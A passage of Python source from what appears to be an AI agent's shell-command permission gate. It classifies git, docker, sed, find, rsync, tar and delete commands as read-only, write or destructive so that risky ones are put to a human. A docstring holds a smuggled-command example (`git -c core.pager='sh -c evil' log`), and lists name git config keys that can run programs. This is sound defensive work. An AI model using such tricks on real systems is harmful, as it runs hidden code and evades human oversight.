                index += 1  # the option's value (`--date 'yesterday'`)
            continue
        if token.startswith("-") and token != "-":
            for position, letter in enumerate(token[1:], start=1):
                if letter == "s":
                    return True
                if letter in DATE_VALUE_LETTERS:
                    if position == len(token) - 1:
                        index += 1  # the value is the next token
                    break
                if letter == "I":
                    break
            continue
        if not token.startswith("+"):
            return True  # `date MMDDhhmm`: a bare operand sets the clock
    return False


def _interpreter_mode(
    key: str, rest: list[str], settings: GateSettings
) -> tuple[str, bool]:
    """``-c`` (inline), ``-m MOD``, ``<script>`` or nothing — the four keys of critic finding 5."""
    inline_flags = settings.inline_code_flags.get(key, ())
    if key in CASE_FOLDED_FLAG_INTERPRETERS:
        # The inline flag can sit behind an option that takes a value, and need not start with a
        # dash at all (`cmd /c`), so it is looked for everywhere before the positional rule.
        found = next(
            (flag for flag in (_inline_flag(token, inline_flags, fold=True) for token in rest)
             if flag),
            None,
        )
        if found:
            return found, True
    index = 0
    while index < len(rest):
        token = rest[index]
        flag = _inline_flag(token, inline_flags)
        if flag:
            return flag, True
        if token == "-m" and index + 1 < len(rest):
            return f"-m {rest[index + 1]}", False
        if not token.startswith("-"):
            return SCRIPT_PLACEHOLDER, False
        index += 1
    return "", False


def _git_config_facts(argv: list[str], settings: GateSettings) -> tuple[str, bool, bool]:
    """``git config …`` → (signature, destructive, read_only) — critic finding F3(a).

    A WRITE to a key in ``settings.git_config_dangerous_keys`` repoints what git will execute on
    some later command, so it is destructive and therefore ungrantable: the signature carries the
    key (``git config core.hooksPath``) because that is the thing the human is being asked about.
    Any other write keeps the plain ``git config`` key and stays grantable; a read
    (``--get``, ``--list``, ``-l``, ``git config KEY`` with no value) is read-only and never asks.
    """
    try:
        tokens = argv[argv.index("config") + 1:]
    except ValueError:  # pragma: no cover - only reached with the "git config" signature
        return GIT_CONFIG_SIGNATURE, False, False

    write, key = _git_config_scan(tokens)
    if write and key and _is_dangerous_git_key(key, settings):
        return f"{GIT_CONFIG_SIGNATURE} {key}", True, False
    return GIT_CONFIG_SIGNATURE, False, not write


def _git_config_tokens_write(tokens: Sequence[str]) -> bool:
    """Do the arguments after ``git config`` write (a flag of the write family, a subcommand, or key and value)?"""
    return _git_config_scan(list(tokens))[0]


def _git_config_scan(tokens: Sequence[str]) -> tuple[bool, str | None]:
    """(is it a write, the key) for the arguments that follow ``git config``."""
    write = False
    key: str | None = None
    index = 0
    while index < len(tokens):
        token = tokens[index]
        name = token.split("=", 1)[0]
        if name in GIT_CONFIG_VALUE_FLAGS:
            index += 1 if "=" in token else 2
            continue
        if token.startswith("-"):
            write = write or name in GIT_CONFIG_WRITE_FLAGS
            index += 1
            continue
        if key is None and token in GIT_CONFIG_WRITE_SUBCOMMANDS:
            write = True
        elif key is None and token in GIT_CONFIG_READ_SUBCOMMANDS:
            pass
        elif key is None:
            key = token
        else:
            # A second positional is the VALUE the key is being set to.
            write = True
        index += 1
    return write, key


def _git_inline_config_segments(
    argv: list[str], settings: GateSettings
) -> list[ShellSegment]:
    """``git -c key=value CMD`` / ``git --config-env=key=VAR CMD`` (:data:`GIT_INLINE_CONFIG_FLAG`).

    A dangerous key becomes its own destructive segment so the host command keeps its own
    signature: ``git -c core.pager='sh -c evil' log`` is still a ``git log``, and it is also a
    config write that nobody would see if the two facts were merged.
    """
    keys: list[str] = []
    index = 1
    while index < len(argv):
        token = argv[index]
        if token == GIT_INLINE_CONFIG_FLAG and index + 1 < len(argv):
            keys.append(argv[index + 1].split("=", 1)[0])
            index += 2
            continue
        if token.startswith(f"{GIT_INLINE_CONFIG_ENV_FLAG}="):
            keys.append(token.split("=", 1)[1].split("=", 1)[0])
            index += 1
            continue
        if token == GIT_INLINE_CONFIG_ENV_FLAG and index + 1 < len(argv):
            keys.append(argv[index + 1].split("=", 1)[0])
            index += 2
            continue
        index += 1
    return [
        _make_segment(
            f"{GIT_CONFIG_SIGNATURE} {key}",
            ("git", "config", key),
            settings,
            [],
            force_destructive=True,
        )
        for key in keys
        if _is_dangerous_git_key(key, settings)
    ]


GIT_INLINE_CONFIG_SAFE_KEYS: tuple[str, ...] = (
    "color.*", "column.*", "advice.*", "i18n.*", "status.*", "pretty.*", "grep.*", "diff.*", "log.*",
    "core.quotepath", "core.abbrev", "core.whitespace", "core.autocrlf", "core.safecrlf", "core.eol",
    "core.precomposeunicode", "core.filemode", "core.ignorecase", "core.untrackedcache",
    "core.commentchar", "core.longpaths", "core.preloadindex", "user.name", "user.email",
    "branch.sort", "tag.sort",
    # IN-51 (it5): display keys that name no program and no file. Not `format.*` (`format.outputDirectory` writes
    # files, `format.signatureFile` reads one), not `merge.*` (`merge.tool`, `merge.<driver>.driver` run programs),
    # not `blame.ignoreRevsFile` (reads a file), not `gc.*` (only the threshold).
    "format.pretty", "format.commitlistformat", "merge.conflictstyle", "merge.verbosity",
    "blame.coloring", "blame.blankboundary", "blame.showroot", "blame.showemail", "blame.date",
    "blame.markignoredlines", "blame.markunblamablelines", "help.autocorrect", "rerere.enabled",
    "rerere.autoupdate", "gc.auto",
)
"""Config keys an inline ``git -c KEY=…`` may set without losing the read-only tier (CR-51 it4): they change
how output looks, not what git opens or runs. The rule is an allow-list because the program-running keys
cannot be enumerated (``remote.<n>.uploadpack``, ``gpg.<f>.program``, ``core.gitProxy``, ``url.*.insteadOf``,
a ``remote.<n>.url`` with an ``ext::`` transport, …): any other key sends the command to the ask tier. A
key on the dangerous list is checked first and is a destructive segment of its own; ``log.showSignature``
runs gpg, so it is not here. Not reachable from config: it can only tighten."""

GIT_EXEC_PATH_FLAG = "--exec-path"


DOCKER_DAEMON_FLAGS = ("-H", "--host", "-c", "--context", "--config", "--tlscacert", "--tlscert", "--tlskey")


def _docker_redirects_daemon(argv: Sequence[str]) -> bool:
    """Does a docker GLOBAL option (before the subcommand) point the client at another daemon or config?

    ``docker -H tcp://x ps`` never kept the read-only tier (its value was read as the subcommand);
    ``docker --host=ssh://x ps`` did. Both are the same question and get the same answer (WR-54 it4)."""
    index = 1
    while index < len(argv) and argv[index].startswith("-"):
        if argv[index].split("=", 1)[0] in DOCKER_DAEMON_FLAGS or argv[index].startswith("-H"):
            return True
        index += 1
    return False


def _git_global_options(argv: Sequence[str]) -> list[str]:
    """The tokens of ``git``'s global options: everything between ``git`` and the subcommand, values included."""
    value_flags = SUBCOMMAND_VALUE_FLAGS.get("git", frozenset())
    index = 1
    while index < len(argv) and argv[index].startswith("-"):
        index += 2 if argv[index] in value_flags else 1
    return list(argv[1:min(index, len(argv))])


def _git_inline_config_pairs(argv: Sequence[str]) -> list[tuple[str, str | None]]:
    """(key, value) of every ``-c KEY[=V]`` / ``--config-env[=]KEY=ENV`` among git's global options.

    The value of ``--config-env`` is the NAME of a variable, so it is returned as None (unknown)."""
    options = _git_global_options(argv)
    pairs: list[tuple[str, str | None]] = []
    index = 0
    while index < len(options):
        token = options[index]
        if token == GIT_INLINE_CONFIG_FLAG and index + 1 < len(options):
            key, equals, value = options[index + 1].partition("=")
            pairs.append((key, value if equals else "true"))
            index += 2
        elif token.startswith(f"{GIT_INLINE_CONFIG_ENV_FLAG}="):
            pairs.append((token.split("=", 1)[1].split("=", 1)[0], None))
            index += 1
        elif token == GIT_INLINE_CONFIG_ENV_FLAG and index + 1 < len(options):
            pairs.append((options[index + 1].split("=", 1)[0], None))
            index += 2
        else:
            index += 1
    return pairs


def _git_inline_config_keys(argv: Sequence[str]) -> list[str]:
    """The keys of every ``-c KEY[=V]`` / ``--config-env[=]KEY=ENV`` among git's global options."""
    return [key for key, _ in _git_inline_config_pairs(argv)]


def _git_redirects_what_runs(argv: Sequence[str]) -> bool:
    """Do git's global options repoint the repository or what git runs (D-49, WR-02 / CR-51 it4)?

    ``--git-dir`` repoints the repository as ``GIT_DIR`` does; ``--exec-path=DIR`` is where
    git finds its ``git-remote-*`` helpers; an inline config key outside :data:`GIT_INLINE_CONFIG_SAFE_KEYS`
    may name a program. Read among the global options only, so ``git rev-parse --git-dir`` stays a read."""
    for token in _git_global_options(argv):
        name = token.split("=", 1)[0]
        # a bare `--exec-path` prints the directory and exits; only `--exec-path=DIR` repoints it (IN-51 it5)
        if name == "--git-dir" or (name == GIT_EXEC_PATH_FLAG and "=" in token):
            return True
    for key, value in _git_inline_config_pairs(argv):
        lowered = key.lower()
        if lowered == "log.showsignature":
            if value is None or value.lower() not in ("false", "no", "off", "0"):
                return True  # switched on, it runs gpg
            continue
        if not any(fnmatch.fnmatchcase(lowered, pattern) for pattern in GIT_INLINE_CONFIG_SAFE_KEYS):
            return True
    return False


def _is_dangerous_git_key(key: str, settings: GateSettings) -> bool:
    """Match one config key against ``settings.git_config_dangerous_keys``.

    ``*`` globs the rest of the key (``url.*.insteadOf`` covers ``url.https://x/.insteadOf``, dots
    and slashes included) and the comparison is case-insensitive, as git treats section and
    variable names.
    """
    lowered = key.lower()
    return any(
        fnmatch.fnmatchcase(lowered, pattern.lower())
        for pattern in settings.git_config_dangerous_keys
    )


def _first_subcommand(head: str, rest: list[str]) -> tuple[str, list[str]] | None:
    """First positional argument and what follows it, skipping global flags and their values.

    A flag before ``localharness``'s subcommand makes the whole flag-led form one key (that flag, then the first
    positional): its root flags (completion install) act on their own, so no bare or subcommand grant may cover it.
    The tail is what lets a group take one more word (:data:`NESTED_SUBCOMMAND_GROUPS`); PRD
    §3.2 step 7.
    """
    value_flags = SUBCOMMAND_VALUE_FLAGS.get(head, frozenset())
    index = 0
    while index < len(rest):
        token = rest[index]
        if token.startswith("-"):
            if head == "localharness":
                positional = next((word for word in rest[index + 1:] if not word.startswith("-")), None)
                return (f"{token} {positional}" if positional else token), []
            index += 2 if token in value_flags else 1
            continue
        return token, rest[index + 1:]
    return None


def _operation_word(base: str, after: list[str]) -> str:
    """The operation this two-word signature is missing, or ``""`` (:data:`SUBCOMMAND_OPERATION_WORDS`).

    ``after`` is everything past the subcommand. Table order decides, not command-line order, so
    the destructive reading wins when a command carries two spellings.
    """
    prefixes = base in LONG_PREFIX_OPERATION_BASES
    for canonical, spellings in SUBCOMMAND_OPERATION_WORDS.get(base, ()):
        if any(_matches_flag(token, spellings, prefix_long=prefixes) for token in after):
            return canonical
    return ""


LONG_PREFIX_OPERATION_BASES = frozenset({"git branch"})
"""Signatures whose command parses its options with git's parse-options, which accepts any unambiguous PREFIX of
a long option (``git branch --del x`` is ``--delete``): a long spelling in :data:`SUBCOMMAND_OPERATION_WORDS` is
matched by prefix there. Over-matching (a prefix git would call ambiguous) is the safe direction (CR-58 it5)."""


def _destructive_verb(base: str, settings: GateSettings) -> tuple[str, tuple[str, ...]]:
    """The ``destructive_flag_verbs`` entry for this command — (canonical verb, its flags).

    The verb is returned because it may be spelled differently from ``base``: PowerShell and cmd
    are case-insensitive about command names as well as flags, so ``remove-item -recurse -force x``
    is ``Remove-Item -Recurse -Force`` and has to reach the same key (v0.14 critic A4). Folding is
    limited to the entries whose flags carry their own lead character (:data:`SPELLED_FLAG_LEADERS`)
    — the POSIX verbs stay case-sensitive, where ``R`` and ``r`` are different flags and ``RM`` is
    not ``rm``.
    """
    canonical = settings.destructive_flag_verbs.get(base)
    if canonical is not None:
        return base, canonical
    lowered = base.lower()
    for verb, flags in settings.destructive_flag_verbs.items():
        if verb.lower() == lowered and _is_spelled_flag_verb(flags):
            return verb, flags
    return base, ()


def _is_spelled_flag_verb(canonical: tuple[str, ...]) -> bool:
    """Does this entry spell its flags in full, lead character included? :data:`SPELLED_FLAG_LEADERS`"""
    return bool(canonical) and all(flag[:1] in SPELLED_FLAG_LEADERS for flag in canonical)


def _spelled_flags(canonical: tuple[str, ...], rest: list[str]) -> str:
    """Windows flag suffix: the flags found, in the verb's own order, spelled as the table spells
    them (``Remove-Item -Recurse -Force``).

    A dash flag matches case-insensitively by PREFIX, because PowerShell accepts any unambiguous
    abbreviation (``-r``, ``-rec``, ``-Recurse``); a slash flag matches folded but whole, because
    cmd's do not abbreviate. A bare ``-`` matches nothing.
    """
    found = [
        flag for flag in canonical
        if any(_matches_spelled_flag(token, flag) for token in rest)
    ]
    return "".join(f" {flag}" for flag in found)


def _matches_spelled_flag(token: str, flag: str) -> bool:
    """One token against one fully-spelled Windows flag (see :func:`_spelled_flags`)."""
    if flag.startswith("-"):
        return len(token) > 1 and flag.lower().startswith(token.lower())
    return token.lower() == flag.lower()


def _destructive_flags(base: str, rest: list[str], settings: GateSettings) -> str:
    """Canonical flag suffix for a verb in ``settings.destructive_flag_verbs``, else ``""``."""
    _, canonical = _destructive_verb(base, settings)
    if not canonical:
        return ""
    if _is_spelled_flag_verb(canonical):
        return _spelled_flags(canonical, rest)
    found: set[str] = set()
    for token in rest:
        if not token.startswith("-") or token == "-":
            continue
        if token.startswith("--"):
            atoms = [token[2:].split("=", 1)[0]]
        else:
            atoms = list(token[1:])
        for atom in atoms:
            for candidate in FLAG_ALIASES.get(atom, (atom,)):
                if candidate in canonical:
                    found.add(candidate)
                    break
    shorts = [flag for flag in canonical if flag in found and len(flag) == 1]
    longs = [flag for flag in canonical if flag in found and len(flag) > 1]
    suffix = f" -{''.join(shorts)}" if shorts else ""
    return suffix + "".join(f" --{flag}" for flag in longs)


def _matches_flag(
    token: str, spellings: tuple[str, ...], attached_value_letters: str = "", *, prefix_long: bool = False
) -> bool:
    """Does this token carry one of these flags — exact, long-with-value, or inside a cluster?

    Short options cluster, so ``sed -Ei`` is ``sed -i`` with extended regexes. The old test was
    ``token.startswith("-i")``, which saw only the cluster's FIRST letter: ``-Ei``, ``-ni`` and
    ``-ri`` all signed as a plain read ``sed`` with no write target (finding R7).

    ``attached_value_letters`` are the letters whose argument may be attached (sed's ``-e``,
    ``-f``, ``-l``): everything after one of them is that argument, not more flags, so
    ``sed -e's/i/x/'`` is not an in-place edit. A flag's own attached suffix is still its own —
    ``-i.bak`` is ``-i`` (sed(1)).
    """
    for spelling in spellings:
        if token == spelling or token.startswith(f"{spelling}="):
            return True
        if prefix_long and spelling.startswith("--") and token.startswith("--") and len(token) > 2:
            if spelling[2:].startswith(token[2:].split("=", 1)[0]):
                return True
        if len(spelling) != 2 or not spelling.startswith("-"):
            continue
        if not token.startswith("-") or token.startswith("--"):
            continue
        for letter in token[1:]:
            if letter == spelling[1]:
                return True
            if letter in attached_value_letters:
                break
    return False


# --------------------------------------------------------------------------- step 8

def _write_targets(signature: str, argv: tuple[str, ...], settings: GateSettings) -> list[str]:
    """PRD §3.2 step 8: the paths this command names as destinations (critic finding 2)."""
    if not argv:
        return []
    head = argv[0]
    # Computed BEFORE the write_shaped_commands gate (D-56): these commands are not in that list,
    # and a machine override of it must neither drop their targets nor count as a loosening.
    if head == FIND_COMMAND:
        return _find_write_targets(argv)
    if head == "sort":
        return _sort_facts(argv)[0]
    if head == "uniq":
        return _uniq_target(argv)
    if head == "tree":
        return _tree_targets(argv)
    if head == "file" and signature == "file -C":
        return _file_compile_targets(argv)
    if head == "sed":
        files = _sed_files(list(argv)) if signature == "sed -i" else []
        return files + _sed_script_facts(argv)[0]
    family = "tar" if head in TAR_FAMILY else head
    if family not in settings.write_shaped_commands:
        return []
    if head == "git":
        return _git_targets(signature, argv)
    rest = list(argv[1:])
    positionals = [token for token in rest if not token.startswith("-")]
    if head in ("tee", "touch", "mkdir"):
        return positionals
    if head in COPY_COMMANDS or head == "ln":
        return _copy_targets(head, rest)
    if head == "dd":
        return [token.split("=", 1)[1] for token in rest if token.startswith("of=")]
    if head == "curl":
        # --output-dir puts every saved file — named by -o or by the URL (-O) — in that folder
        names = _flag_values(rest, ("-o", "--output"), attached=True) or _remote_names(rest)
        folder = _flag_values(rest, ("--output-dir",))
        return [posixpath.join(folder[-1], name) for name in names] if folder else names
    if head == "wget":
        named = _flag_values(rest, ("-O", "--output-document"), attached=True)
        if named:
            return named
        prefix = _flag_values(rest, ("-P", "--directory-prefix"), attached=True)
        return [posixpath.join(prefix[-1], name) for name in _url_leaves(rest)] if prefix else []
    if family == "tar":
        return _flag_values(rest, ("-C", "--directory"), attached=True) or ["."]
    if head == "unzip":
        return _flag_values(rest, ("-d",), attached=True) or ["."]
    return []


POSIX_OPTION_PREFIX = "-"
WINDOWS_OPTION_PREFIX = "/"
"""How the two shells spell an option. POSIX options start with a dash; cmd's start with a
slash, which on a POSIX host is indistinguishable from an absolute path — ``del /s /q build``
would otherwise report ``/s`` and ``/q`` as two targets at the filesystem root, and every
Windows delete would ask. Only a token that is one of the verb's OWN declared slash flags
(``settings.destructive_flag_verbs``) is dropped, so a genuine ``del C:/x`` is untouched."""

FIND_EXPRESSION_STARTERS: tuple[str, ...] = ("(", "!")
"""Where ``find``'s path operands stop and its expression begins (find(1)): the first option,
``(`` or ``!``. Read the operands this way rather than as "every non-option token", or
``find . -name '*.pyc' -delete`` would report the GLOB ``*.pyc`` as a target, be unresolvable,
and ask — on the single most ordinary use of the command."""


def _dotted_variant(head: str) -> str:
    """The family name of a ``family.variant`` command, or the head unchanged.

    ``mkfs.ext4`` → ``mkfs``. A head with no dot, or one that starts with a dot (``./script``,
    a hidden file), is returned as-is so it can only ever match itself.
    """
    family, separator, _variant = head.partition(DOTTED_VARIANT_SEPARATOR)
    return family if separator and family else head


def _pushes_a_ref_deletion(argv: tuple[str, ...]) -> bool:
    """Does this ``git push`` carry a delete refspec? (:data:`GIT_REFSPEC_DELETE_PREFIX`.)

    A refspec whose SOURCE side is empty — a positional beginning with ``:`` — asks the remote to
    delete the ref on the other side of the colon. A bare ``:`` (push every matching branch) is
    not a deletion and is left alone.
    """
    return any(
        token.startswith(GIT_REFSPEC_DELETE_PREFIX) and token != GIT_REFSPEC_DELETE_PREFIX
        for token in argv[1:]
    )


GIT_PUSH_FORCE_SIGNATURE = "git push --force"


def _pushes_a_forced_ref(argv: Sequence[str]) -> bool:
    """Does this ``git push`` carry a ``+REF`` / ``+SRC:DST`` refspec? git-push(1): a leading ``+`` allows the
    non-fast-forward update ``--force`` allows, so it is signed the same way (CR-07 it5)."""
    return any(token.startswith("+") and len(token) > 1 for token in argv[1:])


def destructive_targets(
    signature: str, argv: tuple[str, ...], settings: GateSettings
) -> list[str] | None:
    """The paths a TARGET-SCOPED destructive command operates on, or None when it has none.

    Owner ruling 2026-09-11 ("auto = thinnest interaction; asks only when genuinely dangerous"):
    deleting ``build/`` inside your own project is routine and deleting ``~/Documents`` is not,
    and the only thing separating them is where the command points. The verbs in
    :data:`~localharness.agent.gate_types.TARGET_SCOPED_DESTRUCTIVE_VERBS` therefore report
    their operands here and ``auto`` judges those against the workspace boundary; every other
    destructive command returns None, which ``auto`` reads as "irreversible regardless of
    target — ask".

    The operand reading is deliberately GENEROUS: everything that is not recognisably an option
    is returned, so ``chmod``'s mode and ``chown``'s owner come back as targets too. They
    resolve inside the directory the command runs in and therefore can never hide a target that
    is outside it — whereas a DROPPED path could, which is the failure that matters.
    """
    if not argv:
        return None
    verb = signature.split(" ", 1)[0]
    if verb not in settings.target_scoped_destructive_verbs:
        return None
    rest = list(argv[1:])
    if verb == FIND_COMMAND:
        return _find_operands(rest)
    slash_flags = {
        flag.lower() for flag in settings.destructive_flag_verbs.get(verb, ())
        if flag.startswith(WINDOWS_OPTION_PREFIX)
    }
    return [
        token for token in rest
        if not token.startswith(POSIX_OPTION_PREFIX) and token.lower() not in slash_flags
    ]


REMOVAL_VERBS = frozenset({"rm", "unlink", "rmdir", "mv"})
"""The plain commands that delete a path or move it away (:func:`removal_operands`)."""


def removal_operands(signature: str, argv: tuple[str, ...]) -> list[str]:
    """The paths a plain delete or move-away names: ``rm``, ``unlink``, ``rmdir`` operands and
    every ``mv`` SOURCE (a moved-away file is gone from where it was). ``uv run rm x`` is the
    ``rm`` it runs. Empty for every other command.

    Kept apart from :func:`destructive_targets` and from ``write_targets``: ``rm x`` is not
    destructive by signature (only ``rm -rf`` / ``rm -f`` are), ``mv`` reports only its
    destination as a write, and the verdict needs the operands of exactly these four verbs to ask
    when one of them names a protected config-folder entry (Phase 11, CR-01 it2). Operands only;
    ``--`` ends the options.
    """
    if not argv:
        return []
    if argv[0] == "find":
        return _find_removal_roots(argv)
    if argv[0] == "rsync":
        return _rsync_removal_operands(argv[1:])
    if argv[0] in TAR_FAMILY or argv[0] == "zip":
        moved = moved_into(argv)
        return list(moved[0]) if moved else []
    start = 0
    if signature.startswith(tuple(f"{runner} " for runner in COMPOSING_RUNNERS)):
        start = next((i for i, token in enumerate(argv) if token in REMOVAL_VERBS), len(argv))
    if start >= len(argv) or argv[start] not in REMOVAL_VERBS:
        return []
    verb, rest = argv[start], list(argv[start + 1:])
    if verb == "mv":
        return list(copy_operands(rest).sources)
    out: list[str] = []
    options_over = False
    for token in rest:
        if options_over or not token.startswith(POSIX_OPTION_PREFIX) or token == POSIX_OPTION_PREFIX:
            out.append(token)
        elif token == "--":
            options_over = True
    return out


def _find_removal_roots(argv: Sequence[str]) -> list[str]:
    """The start paths of a ``find`` whose ``-exec`` / ``-execdir`` / ``-ok`` / ``-okdir`` runs a plain
    delete or move (``-exec rm {} \\;``), else nothing (WR-08 it3, ruling taken on the owner's behalf by the
    GSD run). The command it runs names ``{}``, which no static reading can place, so the places it
    searches are what the verdict can ask about. ``-delete`` is already a destructive signature."""
    payloads, _ = _find_payloads(list(argv))
    for payload in payloads:
        words = [word for word in payload if _basename(word) not in PURE_EXEC_WRAPPERS]
        if words and _basename(words[0]) in REMOVAL_VERBS:
            return _find_operands(list(argv[1:]))
    return []


RSYNC_REMOVE_FLAGS = ("--remove-source-files", "--remove-sent-files")


def moved_into(argv: Sequence[str]) -> tuple[tuple[str, ...], str] | None:
    """The sources a ``mv``, ``rsync --remove-*``, ``tar --remove-files`` or ``zip -m`` takes away and the place they go to, as written."""
    if not argv:
        return None
    head, rest = argv[0], list(argv[1:])
    if head == "mv":
        ops = copy_operands(rest)
        return (ops.sources, ops.destination) if ops.destination is not None else None
    positionals = [token for token in rest if not token.startswith("-")]
    if head == "rsync":
        removes = any(token in RSYNC_REMOVE_FLAGS for token in rest)
        return (tuple(positionals[:-1]), positionals[-1]) if removes and len(positionals) >= 2 else None
    if head == "zip":
        moves = any(token == "--move" or (token[:1] == "-" and token[1:2] != "-" and "m" in token) for token in rest)
        return (tuple(positionals[1:]), positionals[0]) if moves and len(positionals) >= 2 else None
    if head in TAR_FAMILY and "--remove-files" in rest:
        archive, operands = _tar_archive(rest)
        return (tuple(operands), archive) if archive is not None else None
    return None


def _tar_archive(rest: Sequence[str]) -> tuple[str | None, list[str]]:
    archive: str | None = None
    operands: list[str] = []
    index = 0
    while index < len(rest):
        token = rest[index]
        index += 1
        if token.startswith("--"):
            name, eq, value = token.partition("=")
            if name == "--file":
                archive, index = (value, index) if eq else (rest[index] if index < len(rest) else None, index + 1)
        elif token.startswith("-") and token != "-":
            if "f" in token:
                tail = token.partition("f")[2]
                archive, index = (tail, index) if tail else (rest[index] if index < len(rest) else None, index + 1)
        else:
            operands.append(token)
    return archive, operands


def _rsync_removal_operands(rest: Sequence[str]) -> list[str]:
    """What an ``rsync`` removes: every source under ``--remove-source-files``, the destination under
    ``--delete`` / ``--delete-*`` / ``--del`` (WR-08 it3). The positionals are read as ``_copy_targets`` reads
    them: the last is the destination and the others are sources."""
    options = [token for token in rest if token.startswith("--")]
    positionals = [token for token in rest if not token.startswith("-")]
    out: list[str] = []
    if any(option in RSYNC_REMOVE_FLAGS for option in options):
        out += positionals[:-1]
    if any(option in ("--delete", "--del") or option.startswith("--delete-") for option in options):
        out += positionals[-1:]
    return out


def xargs_runs_a_removal(argv: Sequence[str]) -> bool:
    """Does this ``xargs`` run a plain ``rm`` / ``unlink`` / ``rmdir`` / ``mv``? (WR-56 it3.) The paths it
    deletes come from standard input, so the verdict asks when a sibling command of the same line names a
    config folder (``find <cfg> | xargs rm``)."""
    if not argv or argv[0] != "xargs":
        return False
    words = [word for word in _command_payload(list(argv)) if _basename(word) not in PURE_EXEC_WRAPPERS]
    return bool(words) and _basename(words[0]) in REMOVAL_VERBS


def _find_operands(rest: list[str]) -> list[str]:
    """``find``'s path operands: every token before the expression starts (find(1)).

    A ``find`` with no operand searches the current directory, which is what the fallback says.
    """
    out: list[str] = []
    for token in rest:
        if token.startswith(POSIX_OPTION_PREFIX) or token in FIND_EXPRESSION_STARTERS:
            break
        out.append(token)
    return out or [CURRENT_DIRECTORY]


def _git_targets(signature: str, argv: tuple[str, ...]) -> list[str]:
    """The directory a ``git`` subcommand creates (:data:`GIT_DESTINATION_SHAPES`), or nothing.

    Every other git signature returns no target: git writes inside the repository it is already
    in, which the workspace boundary already covers — these four choose where the repository goes.
    Besides them, ``git diff|log|show --output`` writes a file and ``git diff --no-index`` diffs
    arbitrary filesystem paths (:data:`GIT_NO_INDEX_FLAG`); those paths are reported too, and
    a plain ``git diff`` / ``git log`` / ``git show`` still reports nothing.
    """
    words = signature.split()
    outputs = _git_output_targets(words[1] if len(words) >= 2 else "", argv)
    shape = GIT_DESTINATION_SHAPES.get(signature)
    if shape is None:
        return outputs
    return outputs + _git_destination_targets(signature, argv, shape)


def _git_destination_targets(
    signature: str, argv: tuple[str, ...], shape: tuple[frozenset[str], str]
) -> list[str]:
    """The directory ``clone`` / ``worktree add`` / ``submodule add`` creates (:data:`GIT_DESTINATION_SHAPES`)."""
    value_flags, rule = shape
    rest = list(argv[1:])
    for word in signature.split()[1:]:  # step past `clone` / `worktree add` / `submodule add`
        if word in rest:
            rest = rest[rest.index(word) + 1:]
    positionals = _positionals(rest, value_flags)
    if rule == GIT_DESTINATION_FIRST:
        return positionals[:1]
    if rule == GIT_DESTINATION_FIRST_OR_CWD:
        return positionals[:1] or [CURRENT_DIRECTORY]
    if len(positionals) >= 2:
        return positionals[-1:]
    return [_repository_name(positionals[0])] if positionals else []


def _find_write_targets(argv: Sequence[str]) -> list[str]:
    """The files ``find -fprint/-fprint0/-fprintf/-fls`` writes (:data:`FIND_WRITE_PRIMARY_PREFIX`).

    A ``-exec`` / ``-ok`` payload is skipped to its terminator: ``find . -exec grep -fprint x {} \\;``
    hands ``-fprint`` to ``grep``, not to find.
    """
    out: list[str] = []
    index = 1
    while index < len(argv):
        token = argv[index]
        index += 1
        if token in FIND_PAYLOAD_PRIMARIES:
            while index < len(argv) and argv[index] not in FIND_PAYLOAD_TERMINATORS:
                index += 1
            index += 1
        elif token.startswith(FIND_WRITE_PRIMARY_PREFIX) or token in FIND_WRITE_PRIMARIES:
            if index < len(argv):
                out.append(argv[index])
                index += 1
    return out


def _sort_facts(argv: Sequence[str]) -> tuple[list[str], bool]:
    """``sort`` → (the files ``-o`` / ``--output`` writes, whether ``--compress-program`` runs one).

    Options end at ``--``. A long option is matched on its name before ``=`` as a prefix
    (:data:`SORT_OUTPUT_OPTION`, :data:`SORT_COMPRESS_OPTION`); in a one-dash cluster ``o`` and the
    letters of :data:`SORT_VALUE_LETTERS` take the rest of the cluster, or the next token, as
    their value and end the cluster — so ``-t o`` is a separator and ``-uo out`` an output.
    """
    targets: list[str] = []
    runs_program = False
    index = 1
    while index < len(argv):
        token = argv[index]
        index += 1
        if token == "--":
            break
        if token.startswith("--"):
            name, equals, value = token[2:].partition("=")
            if name and SORT_OUTPUT_OPTION.startswith(name):
                if equals:
                    targets.append(value)
                elif index < len(argv):
                    targets.append(argv[index])
                    index += 1
            elif len(name) >= 2 and SORT_COMPRESS_OPTION.startswith(name):
                runs_program = True
                if not equals:
                    index += 1
            continue
        if token.startswith("-") and token != "-":
            for position, letter in enumerate(token[1:], start=1):
                if letter != "o" and letter not in SORT_VALUE_LETTERS:
                    continue
                attached = token[position + 1:]
                value = attached or (argv[index] if index < len(argv) else "")
                if not attached:
                    index += 1
                if letter == "o" and value:
                    targets.append(value)
                break
    return targets, runs_program


def _uniq_target(argv: Sequence[str]) -> list[str]:
    """``uniq [OPTION]... [INPUT [OUTPUT]]``: the second operand is written (uniq(1)).

    The value of ``-f/-s/-w`` (next token, attached, or ``--skip-fields 1``) is not an operand,
    ``--`` ends the options, and ``-`` alone is an operand (standard input / output).
    """
    operands: list[str] = []
    index = 1
    while index < len(argv):
        token = argv[index]
        index += 1
        if token == "--":
            operands.extend(argv[index:])
            break
        if token.startswith("--"):
            name, equals, _ = token[2:].partition("=")
            if not equals and name and any(opt.startswith(name) for opt in UNIQ_VALUE_OPTIONS):
                index += 1
            continue
        if token.startswith("-") and token != "-":
            for position, letter in enumerate(token[1:], start=1):
                if letter in UNIQ_VALUE_LETTERS:
                    if position == len(token) - 1:  # nothing attached: the value is the next token
                        index += 1
                    break
            continue
        operands.append(token)
    return operands[1:2]


def _tree_targets(argv: Sequence[str]) -> list[str]:
    """``tree -o FILE``: a one-dash token containing ``o`` writes to the text after the letter, or
    to the next token when ``o`` is its last letter (``-o out``, ``-ao out``, ``-oout``)."""
    out: list[str] = []
    index = 1
    while index < len(argv):
        token = argv[index]
        index += 1
        if not token.startswith("-") or token.startswith("--") or TREE_OUTPUT_LETTER not in token[1:]:
            continue
        attached = token.split(TREE_OUTPUT_LETTER, 1)[1]
        if attached:
            out.append(attached)
        elif index < len(argv):
            out.append(argv[index])
            index += 1
    return out


def _runs_named_program(argv: Sequence[str]) -> bool:
    """Does this command's own flag name a program for it to run? (D-23, D-50, D-51, D-52.)

    ``rg --pre CMD`` / ``--hostname-bin CMD``, ``sort --compress-program P``, ``git grep -O`` /
    ``--open-files-in-pager`` and a ``sed`` script's ``e`` / ``s///e`` / ``-f`` all execute something the model chose from inside a command the
    read-only tier would otherwise wave through. The segment is then inline: guarded asks
    ``interpreter-inline``, read-only denies.
    """
    head = argv[0] if argv else ""
    if head == "rg":
        for token in argv[1:]:
            if token == "--":
                break
            if any(token == flag or token.startswith(f"{flag}=") for flag in RG_PROGRAM_FLAGS):
                return True
        return False
    if head == "sort":
